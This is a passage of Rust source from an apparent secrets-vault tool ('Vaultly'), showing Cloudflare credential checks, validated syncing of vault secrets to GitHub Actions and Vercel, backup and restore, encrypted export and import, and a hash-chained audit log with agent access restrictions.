        let token = secrets.get("CLOUDFLARE_API_TOKEN").and_then(|v| v.as_str());
        let email = secrets.get("CLOUDFLARE_EMAIL").and_then(|v| v.as_str());
        let api_key = secrets.get("CLOUDFLARE_API_KEY").and_then(|v| v.as_str());
        let account_id = secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str());

        if token.is_none() && !(email.is_some() && api_key.is_some()) {
            return Ok((
                false,
                format!(
                    "No Cloudflare credentials in '{}'. Need CLOUDFLARE_API_TOKEN or CLOUDFLARE_EMAIL + CLOUDFLARE_API_KEY.",
                    vault_name
                ),
            ));
        }

        let mut probes: Vec<String> = Vec::new();
        if let Some(id) = account_id {
            probes.push(format!("/accounts/{}", urlencode(id)));
        }
        probes.push("/zones?per_page=1".to_string());
        probes.push(if token.is_some() {
            "/user/tokens/verify".to_string()
        } else {
            "/user".to_string()
        });

        let mut failures: Vec<String> = Vec::new();
        for path in probes {
            let (ok, detail) = self.cf_probe(vault_name, &path, ctx).await?;
            if ok {
                return Ok((true, format!("Credential is valid ✓ ({})", detail)));
            }
            failures.push(detail);
        }
        Ok((
            false,
            format!("Credential is not usable: {}", failures.join("; ")),
        ))
    }

    // ─── GitHub secret sync ─────────────────────────────
    //
    // Brokered copy of one vault credential into a GitHub Actions repository
    // secret. The value travels vault -> `gh` child stdin only; it is never
    // returned to the caller, logged, or placed on a command line. Names are
    // strictly validated so agent-controlled inputs cannot reshape the fixed
    // `gh secret set` invocation. `gh` authenticates with the human's existing
    // login (keychain/credential helper), so no GitHub token is stored in any
    // vault for this operation.

    /// Validate `owner/repo` without accepting flags, paths, or URLs.
    fn validate_github_repo(repo: &str) -> Result<()> {
        let valid_part = |part: &str| {
            !part.is_empty()
                && part.len() <= 100
                && part
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.')
        };
        match repo.split_once('/') {
            Some((owner, name)) if valid_part(owner) && valid_part(name) => Ok(()),
            _ => Err(VaultError::InvalidRequest(
                "GitHub repo must look like 'owner/name' (letters, numbers, '-', '_', '.')".into(),
            )),
        }
    }

    /// Validate a GitHub Actions secret name (uppercase, digits, underscore).
    fn validate_github_secret_name(name: &str) -> Result<()> {
        if name.len() <= 64
            && !name.is_empty()
            && name
                .chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        {
            Ok(())
        } else {
            Err(VaultError::InvalidRequest(
                "GitHub secret name must be 1-64 chars of A-Z, 0-9, '_'".into(),
            ))
        }
    }

    /// Validate a GitHub environment name (letters, numbers, '-', '_').
    fn validate_github_env(env: &str) -> Result<()> {
        if !env.is_empty()
            && env.len() <= 100
            && env
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        {
            Ok(())
        } else {
            Err(VaultError::InvalidRequest(
                "GitHub environment must be 1-100 chars of letters, numbers, '-', '_'".into(),
            ))
        }
    }

    /// Environment for the `gh` child. Human callers keep their `HOME`. For
    /// agent callers, `HOME` comes from the owner's passwd entry and
    /// `GH_CONFIG_DIR` is pinned beneath it, and a gh config that reroutes
    /// traffic (`http_unix_socket`) or authenticates a host other than
    /// github.com is refused: whoever launched Vaultly must not be able to
    /// point `gh` at a listener of their own.
    fn github_cli_env(&self, agent: bool) -> Result<Vec<(String, String)>> {
        if !agent {
            let mut env = Vec::new();
            if let Some(home) = std::env::var_os("HOME") {
                env.push(("HOME".to_string(), home.to_string_lossy().into_owned()));
            }
            return Ok(env);
        }
        let home = self
            .owner_home_override
            .clone()
            .or_else(owner_home_dir)
            .ok_or_else(|| {
                VaultError::Policy("cannot resolve the owner's home directory for gh".into())
            })?;
        let config_dir = home.join(".config").join("gh");
        for file in ["config.yml", "hosts.yml"] {
            let Ok(raw) = std::fs::read_to_string(config_dir.join(file)) else {
                continue;
            };
            for raw_line in raw.lines() {
                let line = raw_line.trim_start();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                if let Some(rest) = line.strip_prefix("http_unix_socket:") {
                    let value = rest.trim().trim_matches(|c| c == '"' || c == '\'');
                    if !value.is_empty() {
                        return Err(VaultError::Policy(
                            "refusing GitHub sync: the gh config sets http_unix_socket".into(),
                        ));
                    }
                }
                // hosts.yml lists authenticated hosts as top-level keys.
                if file == "hosts.yml"
                    && !raw_line.starts_with(char::is_whitespace)
                    && line.ends_with(':')
                {
                    let host = line.trim_end_matches(':').trim().trim_matches('"');
                    if host != "github.com" {
                        return Err(VaultError::Policy(format!(
                            "refusing GitHub sync: the gh config authenticates a non-default host '{host}'"
                        )));
                    }
                }
            }
        }
        Ok(vec![
            ("HOME".to_string(), home.to_string_lossy().into_owned()),
            (
                "GH_CONFIG_DIR".to_string(),
                config_dir.to_string_lossy().into_owned(),
            ),
        ])
    }

    /// Describe a GitHub Actions copy, refusing malformed input before any
    /// authorization or approval request is based on it.
    pub fn github_sync_scope(
        source_vault: &str,
        source_key: &str,
        repo: &str,
        secret_name: &str,
        env: Option<&str>,
    ) -> Result<OperationScope> {
        Self::validate_github_repo(repo)?;
        Self::validate_github_secret_name(secret_name)?;
        // Environment secrets shadow repo secrets for jobs pinned to that
        // environment; syncing the repo copy alone leaves CI broken.
        if let Some(env) = env {
            Self::validate_github_env(env)?;
        }
        Self::validate_source_key(source_key)?;
        Ok(OperationScope::github_sync(
            source_vault,
            source_key,
            repo,
            secret_name,
            env,
        ))
    }

    /// [`github_sync_scope`](Self::github_sync_scope) for a Vercel copy.
    pub fn vercel_sync_scope(
        source_vault: &str,
        source_key: &str,
        project: &str,
        env_name: &str,
        target: &str,
        team_id: Option<&str>,
    ) -> Result<OperationScope> {
        Self::validate_vercel_slug(project, "project")?;
        if env_name.is_empty()
            || env_name.len() > 128
            || !env_name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        {
            return Err(VaultError::InvalidRequest(
                "invalid Vercel environment name".into(),
            ));
        }
        if !matches!(target, "production" | "preview" | "development") {
            return Err(VaultError::InvalidRequest(
                "Vercel target must be production, preview, or development".into(),
            ));
        }
        if let Some(team) = team_id {
            Self::validate_vercel_slug(team, "team id")?;
        }
        Self::validate_source_key(source_key)?;
        Ok(OperationScope::vercel_sync(
            source_vault,
            source_key,
            project,
            env_name,
            Some(target),
            team_id,
        ))
    }

    /// [`github_sync_scope`](Self::github_sync_scope) for setting or deleting
    /// one Worker secret.
    pub fn worker_secret_scope(
        vault_name: &str,
        action: &str,
        script_name: &str,
        name: Option<&str>,
    ) -> Result<OperationScope> {
        if !matches!(action, "set" | "delete") {
            return Err(VaultError::UnknownSecretAction(action.to_string()));
        }
        let name = name.ok_or_else(|| VaultError::RequiredField("name".into(), action.into()))?;
        // Names are validated before any URL is built (no `.`/`..` segments).
        Self::validate_worker_name(script_name)?;
        Self::validate_worker_secret_name(name)?;
        Ok(OperationScope::worker_secret(
            vault_name,
            action,
            script_name,
            name,
        ))
    }

    fn validate_source_key(key: &str) -> Result<()> {
        if key.trim().is_empty() || key.chars().any(char::is_control) {
            return Err(VaultError::InvalidRequest(
                "source key name is invalid".into(),
            ));
        }
        Ok(())
    }

    /// Copy one credential from a vault into a GitHub Actions repository
    /// secret. Returns names-only status; the value is never exposed.
    pub async fn sync_github_secret(
        &mut self,
        source_vault: &str,
        source_key: &str,
        repo: &str,
        secret_name: &str,
        env: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<String> {
        let scope = Self::github_sync_scope(source_vault, source_key, repo, secret_name, env)?;
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        let result = self
            .github_sync_authorized(source_vault, source_key, repo, secret_name, env, ctx)
            .await;
        self.finish_operation(ctx, guard, result, |_| {
            Outcome::succeeded(Some(Verification::Accepted))
        })
    }

    async fn github_sync_authorized(
        &mut self,
        source_vault: &str,
        source_key: &str,
        repo: &str,
        secret_name: &str,
        env: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<String> {
        let key = self.require_unlocked_copy()?;
        if let Some((name, meta)) = self
            .store
            .get_secret_meta(source_vault, &key)?
            .iter()
            .find(|(name, meta)| name.as_str() == source_key && meta.expired)
        {
            return Err(Self::expired_error(source_vault, name, meta));
        }
        let secrets = self.read_secrets(source_vault)?;
        let value = secrets
            .get(source_key)
            .and_then(|v| v.as_str())
            .ok_or_else(|| VaultError::SecretNotFound(source_key.into(), source_vault.into()))?;
        if value.is_empty() {
            return Err(VaultError::InvalidRequest(
                "source credential is empty".into(),
            ));
        }
        // Borrow as &str so the scrubber never clones the value.
        let secret_values = [value];
        let audit_subject = format!(
            "vault={} key={} repo={} env={} secret={}",
            source_vault,
            source_key,
            repo,
            env.unwrap_or("-"),
            secret_name
        );
        self.spend_approval(ctx)?;
        // Mandatory intent entry: no outbound copy without its record.
        self.audit_required("GITHUB_SYNC", &audit_subject, ctx)?;
        // Invoke `gh` directly: validated names are argv values, and the
        // credential is written only to the child's stdin. Neither the value
        // nor a shell interpolation appears in any process environment.
        let mut args = vec![
            "secret".to_string(),
            "set".to_string(),
            secret_name.to_string(),
            "--repo".to_string(),
            repo.to_string(),
        ];
        if let Some(env) = env {
            args.push("--env".to_string());
            args.push(env.to_string());
        }
        // `gh` authenticates via the human's config file (~/.config/gh); the
        // spawn environment is otherwise cleared, so HOME must be restored.
        // For agent callers HOME (and so the gh config, which can reroute
        // gh's traffic) is the owner's passwd home, not the caller's choice.
        let child_env = self.github_cli_env(Self::is_agent(ctx))?;
        self.enforce_executable_pins("gh", ctx)?;
        self.note_provider_change();
        let result = match self
            .spawn("gh", &args, &child_env, None, 120_000, Some(value))
            .await
        {
            Ok(result) => result,
            Err(e) => {
                self.audit(
                    "GITHUB_SYNC_RESULT",
                    &format!("{audit_subject} status=error (failed to start)"),
                    ctx,
                );
                return Err(e);
            }
        };
        self.audit(
            "GITHUB_SYNC_RESULT",
            &format!(
                "{audit_subject} status={} exit={}",
                if result.code == 0 {
                    "success"
                } else {
                    "failed"
                },
                result.code
            ),
            ctx,
        );
        // Scrub before any error text can reach the caller.
        let stdout = scrub_output(&result.stdout, &secret_values);
        let stderr = scrub_output(&result.stderr, &secret_values);
        if stdout != result.stdout || stderr != result.stderr {
            self.audit(
                "SCRUB",
                "Scrubbed secret values from GitHub sync output",
                ctx,
            );
        }
        if result.code != 0 {
            return Err(VaultError::CommandFailed(
                format!(
                    "GitHub secret sync to '{}/{}' (env {})",
                    repo,
                    secret_name,
                    env.unwrap_or("-")
                ),
                result.code,
                failure_output_detail(&stdout, &stderr),
            ));
        }
        Ok(format!(
            "Synced '{}' from vault '{}' to GitHub secret '{}/{}' (env {}, value never shown)",
            source_key,
            source_vault,
            repo,
            secret_name,
            env.unwrap_or("-")
        ))
    }

    /// Copy one vault credential into a Vercel project environment variable.
    /// The value travels vault -> Vercel only; it is never returned, logged,
    /// or placed on a command line. The same vault must hold `VERCEL_TOKEN`.
    #[allow(
        clippy::too_many_arguments,
        reason = "each argument is a separate, named input"
    )]
    pub async fn sync_vercel_env(
        &mut self,
        source_vault: &str,
        source_key: &str,
        project: &str,
        env_name: Option<&str>,
        target: &str,
        team_id: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<String> {
        let (project, target) = (project.trim(), target.trim());
        let env_name = env_name.unwrap_or(source_key);
        let scope =
            Self::vercel_sync_scope(source_vault, source_key, project, env_name, target, team_id)?;
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        let result = self
            .vercel_sync_authorized(
                source_vault,
                source_key,
                project,
                env_name,
                target,
                team_id,
                ctx,
            )
            .await;
        self.finish_operation(ctx, guard, result, |_| {
            Outcome::succeeded(Some(Verification::Accepted))
        })
    }

    #[allow(
        clippy::too_many_arguments,
        reason = "each argument is a separate, named input"
    )]
    async fn vercel_sync_authorized(
        &mut self,
        source_vault: &str,
        source_key: &str,
        project: &str,
        env_name: &str,
        target: &str,
        team_id: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<String> {
        let key = self.require_unlocked_copy()?;
        if let Some((name, meta)) = self
            .store
            .get_secret_meta(source_vault, &key)?
            .iter()
            .find(|(name, meta)| name.as_str() == source_key && meta.expired)
        {
            return Err(Self::expired_error(source_vault, name, meta));
        }
        let secrets = self.read_secrets(source_vault)?;
        let value = secrets
            .get(source_key)
            .and_then(|v| v.as_str())
            .ok_or_else(|| VaultError::SecretNotFound(source_key.into(), source_vault.into()))?;
        let token = secrets
            .get("VERCEL_TOKEN")
            .and_then(|v| v.as_str())
            .filter(|t| !t.is_empty())
            .ok_or_else(|| {
                VaultError::SecretNotFound("VERCEL_TOKEN".into(), source_vault.into())
            })?;
        if value.is_empty() {
            return Err(VaultError::InvalidRequest(
                "source credential is empty".into(),
            ));
        }
        // The brokered bearer token is a credential too: an owner who marks it
        // expired has stopped its use.
        self.reject_expired_keys(source_vault, &secrets, &["VERCEL_TOKEN"])?;

        let audit_subject = format!(
            "vault={} key={} project={} env={} target={}",
            source_vault, source_key, project, env_name, target
        );
        self.spend_approval(ctx)?;
        // Mandatory intent entry: no outbound copy without its record.
        self.audit_required("VERCEL_SYNC", &audit_subject, ctx)?;

        let mut url = format!(
            "{}/v10/projects/{}/env?upsert=true",
            self.vercel_base,
            urlencode(project)
        );
        if let Some(team) = team_id {
            url.push_str(&format!("&teamId={}", urlencode(team)));
        }
        let body = serde_json::json!({
            "key": env_name,
            "value": value,
            "type": "encrypted",
            "target": [target],
        });
        let client = http_client()?;
        self.note_provider_change();
        let res = match send_with_retry(client.post(&url).bearer_auth(token).json(&body)).await {
            Ok(res) => res,
            Err(e) => {
                self.audit(
                    "VERCEL_SYNC_RESULT",
                    &format!("{audit_subject} status=error (request failed)"),
                    ctx,
                );
                return Err(VaultError::Provider("Vercel".into(), e.to_string()));
            }
        };
        let status = res.status().as_u16();
        let text = res.text().await.unwrap_or_default();
        // Vercel can accept the request and still list the variable under
        // `failed`; the project then keeps its old value.
        let rejected = serde_json::from_str::<Value>(&text)
            .ok()
            .and_then(|answer| answer.get("failed")?.as_array().map(|f| !f.is_empty()))
            .unwrap_or(false);
        let done = (200..300).contains(&status) && !rejected;
        self.audit(
            "VERCEL_SYNC_RESULT",
            &format!(
                "{audit_subject} status={} http={status}",
                if done { "success" } else { "failed" }
            ),
            ctx,
        );
        let scrubbed = scrub_output(&text, &[value, token]);
        if !done {
            let detail: String = scrubbed.chars().take(400).collect();
            return Err(VaultError::Provider(
                "Vercel".into(),
                format!("environment sync failed (HTTP {status}): {detail}"),
            ));
        }
        Ok(format!(
            "Synced '{}' from vault '{}' to Vercel project '{}' env '{}' ({}) — value never shown",
            source_key, source_vault, project, env_name, target
        ))
    }

    /// Vercel project names and team ids are URL path/query components; keep
    /// them to a conservative set so nothing can inject path segments.
    fn validate_vercel_slug(value: &str, label: &str) -> Result<String> {
        let v = value.trim();
        if v.is_empty()
            || v.len() > 100
            || v.starts_with('.')
            || !v
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        {
            return Err(VaultError::InvalidRequest(format!(
                "invalid Vercel {label}"
            )));
        }
        Ok(v.to_string())
    }

    // ─── Backup / Restore ─────────────────────────────────

    pub fn get_encrypted_vaults(&self) -> Map<String, Value> {
        self.store.get_encrypted_vaults()
    }
    /// Fail-closed variant for backup creation: any unreadable or corrupt
    /// vault aborts the backup instead of producing a partial archive.
    pub fn try_get_encrypted_vaults(&self) -> Result<Map<String, Value>> {
        self.store.try_get_encrypted_vaults()
    }
    /// KDF material (salt/verifier) for a backup, so the backup can be restored
    /// into a fresh VAULTLY_DIR with only the master password.
    pub fn get_config_for_backup(&self) -> Result<crate::crypto::VaultConfig> {
        self.store.get_config_for_backup()
    }
    /// Config and vault blobs captured under one shared store lock, for a
    /// backup whose config always matches its vaults.
    pub fn backup_snapshot(&self) -> Result<(crate::crypto::VaultConfig, Map<String, Value>)> {
        self.store.backup_snapshot()
    }
    /// Verify a candidate password against the store's own verifier before it
    /// is reused for encrypted export/import.
    pub fn verify_master_password(&self, password: &str) -> Result<bool> {
        if password.is_empty() {
            return Ok(false);
        }
        let config = self.store.load_config()?;
        let key = config.derive_key(password)?;
        Ok(config.verify_key(&key))
    }
    /// Install backup KDF material into an uninitialized store.
    pub fn restore_config(&self, config: &crate::crypto::VaultConfig) -> Result<()> {
        self.store.restore_config(config)
    }
    pub fn restore_encrypted_vaults(&mut self, vaults: &Map<String, Value>) -> Result<usize> {
        let key = self.require_unlocked_copy()?;
        let count = self.store.restore_encrypted_vaults(vaults, &key)?;
        self.op_vault = None;
        self.audit(
            "RESTORE",
            &format!("{} vaults restored", count),
            CallerContext::owner(),
        );
        Ok(count)
    }
    /// Verified restore: see [`VaultStore::restore_backup`].
    pub fn restore_backup(
        &mut self,
        config: Option<&crate::crypto::VaultConfig>,
        vaults: &Map<String, Value>,
        password: &str,
        options: &crate::vault::RestoreOptions<'_>,
    ) -> Result<crate::vault::RestoreOutcome> {
        // The store writes the RESTORE intent (with any replace removals)
        // before it changes anything, and refuses the restore if it cannot.
        let outcome = match self.store.restore_backup(config, vaults, password, options) {
            Ok(outcome) => outcome,
            Err(e) => {
                let reason: String = e.to_string().chars().take(200).collect();
                self.audit(
                    "RESTORE_FAILED",
                    &format!(
                        "replace={} reencrypt={} error={reason}",
                        options.replace,
                        options.backup_password.is_some()
                    ),
                    CallerContext::owner(),
                );
                return Err(e);
            }
        };
        self.audit(
            "RESTORE",
            &format!(
                "{} vaults restored{}{}",
                outcome.restored,
                if outcome.reencrypted {
                    " (re-encrypted from the backup's key)"
                } else {
                    ""
                },
                if outcome.removed.is_empty() {
                    String::new()
                } else {
                    format!("; replace removed: {}", outcome.removed.join(","))
                }
            ),
            CallerContext::owner(),
        );
        Ok(outcome)
    }

    /// What a restore of this payload would do (no password, no writes).
    pub fn restore_preview(
        &self,
        config: Option<&crate::crypto::VaultConfig>,
        vaults: &Map<String, Value>,
    ) -> Result<crate::vault::RestorePreview> {
        self.store.restore_preview(config, vaults)
    }

    /// Full vault-set integrity check (names and generations only).
    /// Owner-only: the issues name vaults an agent's policy may hide.
    pub fn integrity_issues(&mut self, ctx: &CallerContext) -> Result<Vec<String>> {
        if Self::is_agent(ctx) {
            let error = VaultError::Policy(
                "The integrity report is owner-only: VAULTLY_HUMAN_MODE=1 vaultly integrity".into(),
            );
            return Err(self.audit_denial(ctx, Operation::Admin, "*", error));
        }
        let key = self.require_unlocked_copy()?;
        self.store.integrity_issues(&key)
    }

    /// Owner acceptance of the current files after an integrity alert:
    /// re-seals every file under a fresh salt (password unchanged), then
    /// re-unlocks with the new key.
    pub fn accept_current_files(&mut self, password: &str, ctx: &CallerContext) -> Result<usize> {
        if Self::is_agent(ctx) {
            let error = VaultError::Policy(
                "Only the owner (human mode, typed master password) can accept the files on disk"
                    .into(),
            );
            return Err(self.audit_denial(ctx, Operation::Admin, "*", error));
        }
        // The store writes INTEGRITY_ACCEPT before re-sealing (write-ahead)
        // and refuses if it cannot; a failed re-seal is recorded here.
        let count = match self.store.accept_current_files(password) {
            Ok(count) => count,
            Err(e) => {
                let reason: String = e.to_string().chars().take(200).collect();
                self.audit("INTEGRITY_ACCEPT_FAILED", &format!("error={reason}"), ctx);
                return Err(e);
            }
        };
        let key = self.store.unlock(password)?;
        self.key = Some(key);
        self.unlocked_at = Some(Instant::now());
        self.session_started_at = self.unlocked_at;
        self.last_activity = Instant::now();
        self.reload_owner_policy();
        Ok(count)
    }

    // ─── Encrypted Export / Import ─────────────────────────

    /// Export a vault as an encrypted, portable blob. The blob is encrypted
    /// under the in-memory store key, bound to the export domain, and carries
    /// the store's salt and KDF descriptor: any vaultly instance that knows
    /// the master password imports it, and this store imports it back with
    /// its in-memory key alone. No password is needed or kept.
    pub fn export_encrypted(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<crate::crypto::EncryptedExport> {
        // The blob holds every value of the vault, so agents need the
        // dedicated `export_encrypted` grant, not the names-only `read_keys`.
        let scope = OperationScope::export_encrypted(vault_name);
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        let result = self.export_authorized(vault_name, ctx);
        self.finish_operation(ctx, guard, result, |_| Outcome::succeeded(None))
    }

    fn export_authorized(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<crate::crypto::EncryptedExport> {
        self.spend_approval(ctx)?;
        let key = self.require_unlocked_copy()?;
        let mut entries = self.store.get_secret_entries(vault_name, &key)?;
        if entries.is_empty() {
            return Err(VaultError::VaultEmpty(vault_name.to_string()));
        }
        let count = entries.len();
        // Bind the blob to its source vault (inside the ciphertext).
        let now = chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Millis, true);
        entries.insert(
            EXPORT_SOURCE_VAULT_ENTRY.to_string(),
            crate::crypto::SecretEntry {
                value: vault_name.to_string(),
                created_at: now.clone(),
                updated_at: now,
                expires_at: None,
            },
        );
        let config = self.store.load_config()?;
        let blob = crate::crypto::encrypt_export_with_key(
            &entries,
            &key,
            &config.salt,
            &config.kdf_params(),
        )?;
        self.audit("EXPORT", &format!("{}/{} keys", vault_name, count), ctx);
        Ok(blob)
    }

    /// Whether importing `blob` needs the master password: false for a
    /// current-format export written by this store (same salt and KDF).
    /// Key names and expiries in an encrypted export, for `import --dry-run`.
    /// Values are decrypted only in memory and never returned. A current-format
    /// export from this store uses the in-memory key; any other blob needs the
    /// master password used at export time.
    pub fn export_preview(
        &mut self,
        blob: &crate::crypto::EncryptedExport,
        password: Option<&str>,
    ) -> Result<Vec<(String, Option<String>)>> {
        let entries = if self.export_needs_password(blob) {
            match password {
                Some(password) if !password.is_empty() => {
                    crate::crypto::decrypt_export(blob, password)?
                }
                _ => {
                    return Err(VaultError::Policy(
                        "this export was written by another store, before a rekey, or by an older Vaultly; reading it needs the master password used at export time".to_string(),
                    ))
                }
            }
        } else {
            let key = self.require_unlocked_copy()?;
            crate::crypto::decrypt_export_with_key(blob, &key)?
        };
        Ok(entries
            .into_iter()
            .filter(|(name, _)| name != EXPORT_SOURCE_VAULT_ENTRY)
            .map(|(name, entry)| (name, entry.expires_at.clone()))
            .collect())
    }

    pub fn export_needs_password(&self, blob: &crate::crypto::EncryptedExport) -> bool {
        match self.store.load_config() {
            Ok(config) => !blob.matches_store(&config),
            Err(_) => true,
        }
    }

    /// Import an encrypted export blob into a target vault. Policy, the
    /// killswitch and the unlock state are checked *before* anything is
    /// decrypted. A current-format export from this store decrypts with the
    /// in-memory key; any other blob needs `password` (the master password at
    /// export time) and its embedded salt. The secrets are stored in one
    /// write, keeping each entry's expiry (the stricter of the stored and
    /// imported one).
    ///
    /// Agents may import a blob only into the vault it was exported from:
    /// moving values into another vault would let them use credentials under
    /// that vault's grants.
    pub fn import_encrypted(
        &mut self,
        blob: &crate::crypto::EncryptedExport,
        password: Option<&str>,
        target_vault: &str,
        ctx: &CallerContext,
    ) -> Result<usize> {
        let vault = if target_vault.is_empty() {
            "imported"
        } else {
            target_vault
        };
        // Policy, killswitch and unlock checks come before any decryption.
        self.op(ctx, Operation::Write, vault)?;
        let key_material = self.require_unlocked_copy()?;
        let mut entries = if self.export_needs_password(blob) {
            match password {
                Some(password) if !password.is_empty() => {
                    crate::crypto::decrypt_export(blob, password)?
                }
                _ => {
                    return Err(VaultError::Policy(
                        "this export was written by another store, before a rekey, or by an older Vaultly; importing it needs the master password used at export time".to_string(),
                    ))
                }
            }
        } else {
            crate::crypto::decrypt_export_with_key(blob, &key_material)?
        };
        let source = entries
            .remove(EXPORT_SOURCE_VAULT_ENTRY)
            .map(|e| e.value.clone());
        if Self::is_agent(ctx) && source.as_deref() != Some(vault) {
            return Err(VaultError::Policy(format!(
                "🚫 Permission denied: this encrypted export {} and agents may only import it back into its source vault, not '{vault}'",
                match source.as_deref() {
                    Some(src) => format!("was exported from vault '{src}'"),
                    None => "does not name its source vault".to_string(),
                }
            )));
        }
        if entries.is_empty() {
            return Err(VaultError::VaultEmpty("export".into()));
        }
        // Validate every name and expiry before writing anything.
        for (key, entry) in entries.iter_mut() {
            check_agent_key_name(ctx, key)?;
            entry.expires_at = entry
                .expires_at
                .as_deref()
                .map(crate::crypto::normalize_expiry)
                .transpose()?;
        }
        self.audited_mutation(
            "IMPORT_ENCRYPTED",
            &format!("{}/{} keys", vault, entries.len()),
            ctx,
            |engine| engine.store.import_entries(vault, &entries, &key_material),
        )
    }

    // ─── Audit ────────────────────────────────────────────

    /// Newest-first selection over [`VaultEngine::get_audit_log`] output:
    /// walk the window from the newest line, keep the first `limit` entries
    /// `keep` accepts, and return them oldest-first for display. `limit == 0`
    /// returns nothing. Unparseable lines are skipped. Shared by CLI
    /// `vaultly audit -n` and MCP `vault_audit`, so both show the most recent
    /// activity rather than the oldest entries in the window.
    pub fn select_recent_audit_lines(
        lines: Vec<String>,
        limit: usize,
        mut keep: impl FnMut(&Value) -> bool,
    ) -> Vec<String> {
        let mut selected = Vec::new();
        for line in lines.into_iter().rev() {
            if selected.len() >= limit {
                break;
            }
            let Ok(parsed) = serde_json::from_str::<Value>(&line) else {
                continue;
            };
            if keep(&parsed) {
                selected.push(line);
            }
        }
        selected.reverse();
        selected
    }

    /// Every audit line, oldest first: the rotated generations
    /// (`audit.log.N` … `audit.log.1`) and then the live log.
    pub fn read_all_audit_lines(&self) -> Vec<String> {
        let path = self.store.audit_log_path();
        let mut files: Vec<PathBuf> = (1..=crate::vault::AUDIT_GENERATIONS)
            .rev()
            .map(|n| PathBuf::from(format!("{}.{n}", path.display())))
            .collect();
        files.push(path);
        let mut lines = Vec::new();
        for file in files {
            if let Ok(raw) = fs::read_to_string(&file) {
                lines.extend(raw.lines().map(str::to_string));
            }
        }
        lines
    }

    pub fn get_audit_log(&self, lines: usize) -> Vec<String> {
        let path = self.store.audit_log_path();
        let Ok(raw) = fs::read_to_string(&path) else {
            return vec![];
        };
        let entries: Vec<&str> = raw.lines().collect();
        entries
            .iter()
            .rev()
            .take(lines)
            .rev()
            .map(|s| s.to_string())
            .collect()
    }

    /// Redact stored values from one audit field that can legitimately hold
    /// one (an owner-typed command or URL, provider or child output). Never
    /// use it on agent-chosen identifiers: see [`audit_required`](Self::audit_required).
    pub fn scrub_audit_field(&self, text: &str) -> String {
        if self.key.is_none() {
            return text.to_string();
        }
        let values = Zeroizing::new(self.collect_secret_values());
        let refs: Vec<&str> = values.iter().map(String::as_str).collect();
        scrub_output(text, &refs)
    }

    /// Fire-and-forget audit entry: a failure is reported on stderr. Use
    /// [`VaultEngine::audit_required`] before an action that must not run
    /// unaudited (subprocess launch, outbound sync, Worker-secret change).
    pub fn audit(&mut self, action: &str, detail: &str, ctx: &CallerContext) {
        if let Err(e) = self.audit_required(action, detail, ctx) {
            eprintln!("⚠ Vaultly: failed to write audit entry: {e}");
        }
    }

    /// Audit entry whose failure is returned to the caller, who must then not
    /// perform the action (fail closed).
    pub fn audit_required(
        &mut self,
        action: &str,
        detail: &str,
        ctx: &CallerContext,
    ) -> Result<()> {
        let op = self.active_operation_id();
        self.write_audit(action, detail, ctx, op, None)
    }

    fn write_audit(
        &mut self,
        action: &str,
        detail: &str,
        ctx: &CallerContext,
        op: Option<String>,
        receipt: Option<&crate::receipt::Receipt>,
    ) -> Result<()> {
        let caller = match ctx.caller {
            crate::policy::Caller::Agent => "agent",
            crate::policy::Caller::Human => "human",
        };
        // The detail is written as given, never run through the value
        // scrubber: it carries identifiers an agent chose (vault and key
        // names, target ids, API paths), and redacting them only when they
        // equal a stored value would turn the log, readable through
        // `vault_audit`, into an oracle for guessing values. Fields that can
        // legitimately hold a value (an owner-typed command, a URL) are
        // scrubbed by their caller with [`scrub_audit_field`](Self::scrub_audit_field).
        let detail = detail.to_string();
        let entry = AuditEntry {
            ts: self
                .now()
                .to_rfc3339_opts(chrono::SecondsFormat::Millis, true),
            action: action.to_string(),
            detail,
            caller: caller.to_string(),
            agent: ctx.agent_name.clone(),
            vault: self.op_vault.clone(),
            op,
            receipt: receipt.cloned(),
        };
        // Serialize through AuditEntry, then append through the same chained,
        // rotation-aware writer used by the store so agent audit lines are
        // covered by the hash chain too. An unlocked session also moves the
        // keyed head anchor.
        let entry_val = serde_json::to_value(&entry)?;
        let key = self.key.as_ref().map(|k| k.as_slice());
        self.store.append_audit_line_keyed(&entry_val, key)?;
        Ok(())
    }

    /// Verify the audit chain across every retained generation. When the
    /// session is unlocked, the head anchor is authenticated with a key
    /// derived from the master key as well.
    pub fn verify_audit_chain(&self) -> Result<Vec<(usize, String)>> {
        match self.key.as_ref() {
            Some(key) => self.store.verify_audit_chain_keyed(key),
            None => self.store.verify_audit_chain(),
        }
    }
}

fn same_target_identity(left: &DeploymentTarget, right: &DeploymentTarget) -> bool {
    left.provider == right.provider
        && left.vault == right.vault
        && left.account_id == right.account_id
        && left.project == right.project
        && left.site_id == right.site_id
        && left.project_dir == right.project_dir
        && left.build_command == right.build_command
        && left.output_dir == right.output_dir
        && left.branch == right.branch
        && left.worker_package_deploy == right.worker_package_deploy
}

/// Output captured from one child stream.
#[derive(Debug, Default)]
struct Capture {
    buf: Vec<u8>,
    /// Output beyond [`MAX_BUFFER`] was dropped.
    truncated: bool,
    /// The reader was abandoned before EOF (a descendant that left the
    /// process group still holds the pipe).
    incomplete: bool,
}

type SharedCapture = std::sync::Arc<std::sync::Mutex<Capture>>;

async fn finish_output(task: &mut tokio::task::JoinHandle<()>, capture: &SharedCapture) -> Capture {
    let incomplete = match tokio::time::timeout(Duration::from_secs(1), &mut *task).await {
        Ok(_) => false,
        Err(_) => {
            task.abort();
            true
        }
    };
    let mut guard = capture.lock().unwrap_or_else(|p| p.into_inner());
    let mut out = std::mem::take(&mut *guard);
    out.incomplete |= incomplete;
    out
}

async fn read_capped(stream: &mut (impl AsyncRead + Unpin), capture: &SharedCapture) {
